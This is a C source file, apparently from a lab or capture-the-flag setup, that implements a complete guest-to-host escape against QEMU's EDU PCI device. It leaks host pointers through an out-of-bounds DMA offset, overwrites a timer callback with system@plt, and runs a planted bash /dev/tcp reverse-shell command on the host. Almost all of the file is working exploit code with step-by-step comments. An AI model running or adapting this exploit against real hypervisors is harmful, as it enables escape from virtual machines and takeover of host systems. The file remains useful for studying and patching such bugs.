#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <inttypes.h>
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>

/* ------------------------------------------------------------------------- */
/* EDU device constants (from hw/misc/edu.c)                                  */
/* ------------------------------------------------------------------------- */
#define EDU_VENDOR_ID   0x1234
#define EDU_DEVICE_ID   0x11e8
#define EDU_BAR_SIZE    (1u << 20)

#define EDU_REG_ID        0x00
#define EDU_REG_FACTORIAL 0x08
#define EDU_REG_STATUS    0x20
#define EDU_REG_DMA_SRC   0x80
#define EDU_REG_DMA_DST   0x88
#define EDU_REG_DMA_CNT   0x90
#define EDU_REG_DMA_CMD   0x98

#define EDU_DMA_RUN          0x01
#define EDU_DMA_FROM_PCI     0x00
#define EDU_DMA_TO_PCI       0x02

#define EDU_DMA_START   0x40000
#define EDU_DMA_SIZE    0x1000

/* ------------------------------------------------------------------------- */
/* Host qemu-system-x86_64 offsets — verify against your build:               */
/*   QEMU=.../build-debug/qemu-system-x86_64                                  */
/*   nm $QEMU | grep -w edu_dma_timer                                         */
/*   objdump -d $QEMU | grep '<system@plt>:'                                  */
/*   strings -t x $QEMU | grep -w /bin/sh                                     */
/* ------------------------------------------------------------------------- */
/* QEMU 9.1.0 from the included Dockerfile. For other builds, re-derive
 * with the commands above. */
#define EDU_DMA_TIMER_OFF   0x426130    /* edu_dma_timer in .text       */
#define SYSTEM_PLT_OFF      0x31bca0    /* system@plt                   */

/* offsetof(EduState, dma_buf) — verify with:
 *   gdb -batch -ex 'p &((struct EduState *)0)->dma_buf' $QEMU */
#define EDUSTATE_DMABUF_OFF 0xcc8

/* Reverse-shell payload. The host runs system(this), giving us an
 * interactive bash on the listener. Change host:port for your setup;
 * listener:  nc -lvnp 4444   (on the host running QEMU)              */
#define RSHELL_CMD \
    "bash -c 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1'"

/* ------------------------------------------------------------------------- */
#define die(...) do { fprintf(stderr, "fatal: " __VA_ARGS__); \
                      fprintf(stderr, "\n"); exit(1); } while (0)
#define die_e(msg) do { perror("fatal: " msg); exit(1); } while (0)

/* ------------------------------------------------------------------------- */
/* MMIO accessors. EDU registers are 32-bit; the 64-bit DMA regs are written
 * as two 32-bit halves and sampled on the CMD write.                          */
/* ------------------------------------------------------------------------- */
static inline void mmio_w32(volatile void *bar, uint32_t off, uint32_t v) {
    *(volatile uint32_t *)((char *)bar + off) = v;
}
static inline uint32_t mmio_r32(volatile void *bar, uint32_t off) {
    return *(volatile uint32_t *)((char *)bar + off);
}
static inline void mmio_w64(volatile void *bar, uint32_t off, uint64_t v) {
    mmio_w32(bar, off,     (uint32_t)v);
    mmio_w32(bar, off + 4, (uint32_t)(v >> 32));
}

/* ------------------------------------------------------------------------- */
/* PCI discovery + BAR mapping via sysfs                                      */
/* ------------------------------------------------------------------------- */
static int find_pci_device(uint16_t vid, uint16_t did, char *bdf_out, size_t n)
{
    DIR *d = opendir("/sys/bus/pci/devices");
    if (!d) die_e("opendir /sys/bus/pci/devices");

    struct dirent *e;
    while ((e = readdir(d))) {
        if (e->d_name[0] == '.') continue;
        char path[512];
        unsigned int v, dv;

        snprintf(path, sizeof path, "/sys/bus/pci/devices/%s/vendor", e->d_name);
        FILE *f = fopen(path, "r");
        if (!f) continue;
        if (fscanf(f, "0x%x", &v) != 1) { fclose(f); continue; }
        fclose(f);

        snprintf(path, sizeof path, "/sys/bus/pci/devices/%s/device", e->d_name);
        f = fopen(path, "r");
        if (!f) continue;
        if (fscanf(f, "0x%x", &dv) != 1) { fclose(f); continue; }
        fclose(f);

        if (v == vid && dv == did) {
            snprintf(bdf_out, n, "%s", e->d_name);
            closedir(d);
            return 0;
        }
    }
    closedir(d);
    return -1;
}

static volatile void *map_bar0(const char *bdf, size_t size)
{
    char path[512];
    snprintf(path, sizeof path, "/sys/bus/pci/devices/%s/resource0", bdf);
    int fd = open(path, O_RDWR | O_SYNC);
    if (fd < 0) die_e("open resource0 (needs root)");
    void *bar = mmap(NULL, size, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (bar == MAP_FAILED) die_e("mmap BAR0");
    close(fd);
    return bar;
}

/* PCI COMMAND.bus_master must be 1 for the device to initiate DMA. The kernel
 * driver flips this via pci_set_master(); our user-space mmap of resource0
 * does not, so we set it directly. */
static void pci_enable_bus_master(const char *bdf)
{
    char path[512];
    snprintf(path, sizeof path, "/sys/bus/pci/devices/%s/config", bdf);
    int fd = open(path, O_RDWR);
    if (fd < 0) die_e("open config");

    uint16_t cmd = 0;
    if (pread(fd, &cmd, sizeof cmd, 0x04) != sizeof cmd) die_e("pread COMMAND");
    if (!(cmd & 0x4)) {
        cmd |= 0x4;
        if (pwrite(fd, &cmd, sizeof cmd, 0x04) != sizeof cmd) die_e("pwrite COMMAND");
    }
    close(fd);
}

/* ------------------------------------------------------------------------- */
/* virt -> phys via /proc/self/pagemap                                        */
/* ------------------------------------------------------------------------- */
static uint64_t virt_to_phys(const void *vaddr)
{
    static int pm_fd = -1;
    if (pm_fd < 0) {
        pm_fd = open("/proc/self/pagemap", O_RDONLY);
        if (pm_fd < 0) die_e("open /proc/self/pagemap (needs root)");
    }
    uint64_t v = (uint64_t)vaddr;
    uint64_t ps = sysconf(_SC_PAGESIZE);
    uint64_t entry;
    if (pread(pm_fd, &entry, sizeof entry, (v / ps) * sizeof entry) != sizeof entry)
        die_e("pread pagemap");
    if (!(entry & (1ULL << 63))) die("page %p not present", vaddr);
    uint64_t pfn = entry & ((1ULL << 55) - 1);
    if (pfn == 0) die("PFN zero for %p (need CAP_SYS_ADMIN)", vaddr);
    return pfn * ps + (v % ps);
}

struct dma_buf {
    void   *virt;
    uint64_t phys;
    size_t   size;
};

static struct dma_buf dma_alloc(size_t size)
{
    struct dma_buf b;
    size_t ps = sysconf(_SC_PAGESIZE);
    size = (size + ps - 1) & ~(ps - 1);
    b.virt = mmap(NULL, size, PROT_READ | PROT_WRITE,
                  MAP_PRIVATE | MAP_ANONYMOUS | MAP_LOCKED, -1, 0);
    if (b.virt == MAP_FAILED) die_e("mmap DMA buffer (ulimit -l?)");
    memset(b.virt, 0, size);
    if (mlock(b.virt, size) < 0) die_e("mlock DMA buffer");
    b.phys = virt_to_phys(b.virt);
    b.size = size;
    return b;
}

/* EDU's default dma_mask is (1<<28)-1, so DMA addresses get ANDed to 256 MiB.
 * Spin until the kernel hands us a page with phys < 256 MiB. */
#define EDU_LOW_PHYS_LIMIT  ((uint64_t)1 << 28)
#define LOW_PHYS_TRIES      65536

static struct dma_buf dma_alloc_low(void)
{
    for (int i = 0; i < LOW_PHYS_TRIES; i++) {
        struct dma_buf b = dma_alloc(sysconf(_SC_PAGESIZE));
        if (b.phys < EDU_LOW_PHYS_LIMIT) return b;
        /* keep mlock'd to prevent PFN reuse; do not munmap */
    }
    die("no page below 256 MiB after %d tries", LOW_PHYS_TRIES);
    struct dma_buf z = {0}; return z;
}

/* ------------------------------------------------------------------------- */
/* EDU DMA helpers                                                            */
/* ------------------------------------------------------------------------- */
/* Program SRC/DST/CNT/CMD; spin until RUN clears. */
static void edu_dma_run(volatile void *bar, uint64_t guest_phys,
                        uint64_t dma_buf_off, uint32_t count, uint32_t direction)
{
    if (direction == EDU_DMA_FROM_PCI) {
        mmio_w64(bar, EDU_REG_DMA_SRC, guest_phys);
        mmio_w64(bar, EDU_REG_DMA_DST, dma_buf_off);
    } else {
        mmio_w64(bar, EDU_REG_DMA_SRC, dma_buf_off);
        mmio_w64(bar, EDU_REG_DMA_DST, guest_phys);
    }
    mmio_w64(bar, EDU_REG_DMA_CNT, count);
    mmio_w64(bar, EDU_REG_DMA_CMD, EDU_DMA_RUN | direction);

    for (int i = 0; i < 200; i++) {
        if (!(mmio_r32(bar, EDU_REG_DMA_CMD) & EDU_DMA_RUN)) return;
        usleep(10000);
    }
    die("DMA never completed (RUN bit still set after 2s)");
}

/* Just kick the CMD register and return; used to re-arm dma_timer after we've
 * overwritten its cb. Polling for RUN-clear would hang because the corrupted
 * cb (system@plt) doesn't clear it — only edu_dma_timer does. */
static void edu_dma_trigger_nowait(volatile void *bar, uint32_t direction)
{
    mmio_w64(bar, EDU_REG_DMA_CMD, EDU_DMA_RUN | direction);
}

/* ------------------------------------------------------------------------- */
/* sanity checks                                                              */
/* ------------------------------------------------------------------------- */
static void sanity_factorial(volatile void *bar)
{
    mmio_w32(bar, EDU_REG_FACTORIAL, 5);
    while (mmio_r32(bar, EDU_REG_STATUS) & 0x1) usleep(1000);
    uint32_t r = mmio_r32(bar, EDU_REG_FACTORIAL);
    if (r != 120) die("factorial expected 120 got %u — MMIO is wrong", r);
    printf("[+] factorial sanity: 5! = 120\n");
}

static void sanity_dma_roundtrip(volatile void *bar)
{
    struct dma_buf src = dma_alloc_low();
    struct dma_buf dst = dma_alloc_low();
    const char *msg = "edu dma roundtrip works";
    strcpy(src.virt, msg);

    edu_dma_run(bar, src.phys, EDU_DMA_START, 64, EDU_DMA_FROM_PCI);
    edu_dma_run(bar, dst.phys, EDU_DMA_START, 64, EDU_DMA_TO_PCI);

    if (memcmp(src.virt, dst.virt, strlen(msg)) != 0)
        die("DMA roundtrip mismatch — virt->phys probably wrong");
    printf("[+] DMA roundtrip: \"%s\"\n", (char *)dst.virt);

    munmap(src.virt, src.size);
    munmap(dst.virt, dst.size);
}

/* ------------------------------------------------------------------------- */
/* exploit                                                                    */
/* ------------------------------------------------------------------------- */
static void exploit(volatile void *bar)
{
    /* --- 1. LEAK -----------------------------------------------------------
     * TO_PCI with src = DMA_START - 0x20:
     *   edu.c:157  edu_check_range(0x3FFE0, 0x10, 0x40000, 0x1000)  → just logs
     *   edu.c:158  src -= DMA_START  → 0xFFFFFFFFFFFFFFE0 (unsigned wrap)
     *   edu.c:159  pci_dma_write(... dma_buf + src, ...)
     *                = pci_dma_write(... dma_buf - 0x20, ...)
     * Copies 16 bytes from BEFORE dma_buf into our guest page. The first
     * qword is QEMUTimer.cb = &edu_dma_timer — a host .text pointer. */
    struct dma_buf leak = dma_alloc_low();
    memset(leak.virt, 0xa5, leak.size);
    edu_dma_run(bar, leak.phys, EDU_DMA_START - 0x20, 0x10, EDU_DMA_TO_PCI);

    uint64_t cb_leak     = ((uint64_t *)leak.virt)[0];
    uint64_t opaque_leak = ((uint64_t *)leak.virt)[1];

    /* Valid x86_64 user-space pointer: bits 63:47 must all be zero
     * (canonical, low half). Reject zero / kernel-space / garbage. */
    if (cb_leak == 0 || (cb_leak >> 47) != 0)
        die("leak failed: cb=0x%lx opaque=0x%lx — bug not triggered?",
            cb_leak, opaque_leak);

    uint64_t pie_base    = cb_leak     - EDU_DMA_TIMER_OFF;
    uint64_t system_addr = pie_base    + SYSTEM_PLT_OFF;
    uint64_t cmd_host_addr = opaque_leak + EDUSTATE_DMABUF_OFF; /* &dma_buf[0] */

    printf("[+] leaked cb         = 0x%016lx  (edu_dma_timer)\n", cb_leak);
    printf("[+] leaked opaque     = 0x%016lx  (EduState heap ptr)\n", opaque_leak);
    printf("[+] qemu PIE base     = 0x%016lx\n", pie_base);
    printf("[+] target system@plt = 0x%016lx\n", system_addr);
    printf("[+] &dma_buf (host)   = 0x%016lx\n", cmd_host_addr);

    /* --- 2a. PLANT THE COMMAND STRING --------------------------------------
     * In-bounds FROM_PCI writes our reverse-shell command into dma_buf[0..].
     * dma_buf has 4096 bytes — plenty for any one-liner. */
    struct dma_buf cmd = dma_alloc_low();
    memset(cmd.virt, 0, cmd.size);
    strcpy(cmd.virt, RSHELL_CMD);
    edu_dma_run(bar, cmd.phys, EDU_DMA_START, strlen(RSHELL_CMD) + 1, EDU_DMA_FROM_PCI);
    printf("[+] planted command in dma_buf: \"%s\"\n", RSHELL_CMD);

    /* --- 2b. OVERWRITE cb / opaque -----------------------------------------
     * Same OOB primitive, write direction. 16 bytes at dma_buf-0x20:
     *   [0] cb     <- system@plt
     *   [1] opaque <- &dma_buf[0]  (our planted command string)
     * Next timer fire: (*cb)(opaque) == system(RSHELL_CMD) on the host. */
    struct dma_buf payload = dma_alloc_low();
    uint64_t *p = (uint64_t *)payload.virt;
    p[0] = system_addr;
    p[1] = cmd_host_addr;
    edu_dma_run(bar, payload.phys, EDU_DMA_START - 0x20, 16, EDU_DMA_FROM_PCI);

    /* --- 3. TRIGGER --------------------------------------------------------
     * Any CMD write with RUN=1 calls dma_rw(timer=true) → timer_mod(+100ms).
     * Don't wait for completion: system() blocks the QEMU main thread until
     * the shell exits, so the RUN bit never clears via the normal path. */
    printf("[*] triggering timer fire\n");
    edu_dma_trigger_nowait(bar, EDU_DMA_FROM_PCI);

    munmap(leak.virt,    leak.size);
    munmap(cmd.virt,     cmd.size);
    munmap(payload.virt, payload.size);
}

/* ------------------------------------------------------------------------- */
int main(void)
{
    if (geteuid() != 0) die("run as root");

    char bdf[64];
    if (find_pci_device(EDU_VENDOR_ID, EDU_DEVICE_ID, bdf, sizeof bdf) < 0)
        die("EDU %04x:%04x not found — is `-device edu` set?",
            EDU_VENDOR_ID, EDU_DEVICE_ID);
    printf("[+] EDU at %s\n", bdf);

    pci_enable_bus_master(bdf);
    volatile void *bar = map_bar0(bdf, EDU_BAR_SIZE);
    printf("[+] BAR0 mapped, EDU ID = 0x%08x\n", mmio_r32(bar, EDU_REG_ID));

    sanity_factorial(bar);
    sanity_dma_roundtrip(bar);
    exploit(bar);
    return 0;
}
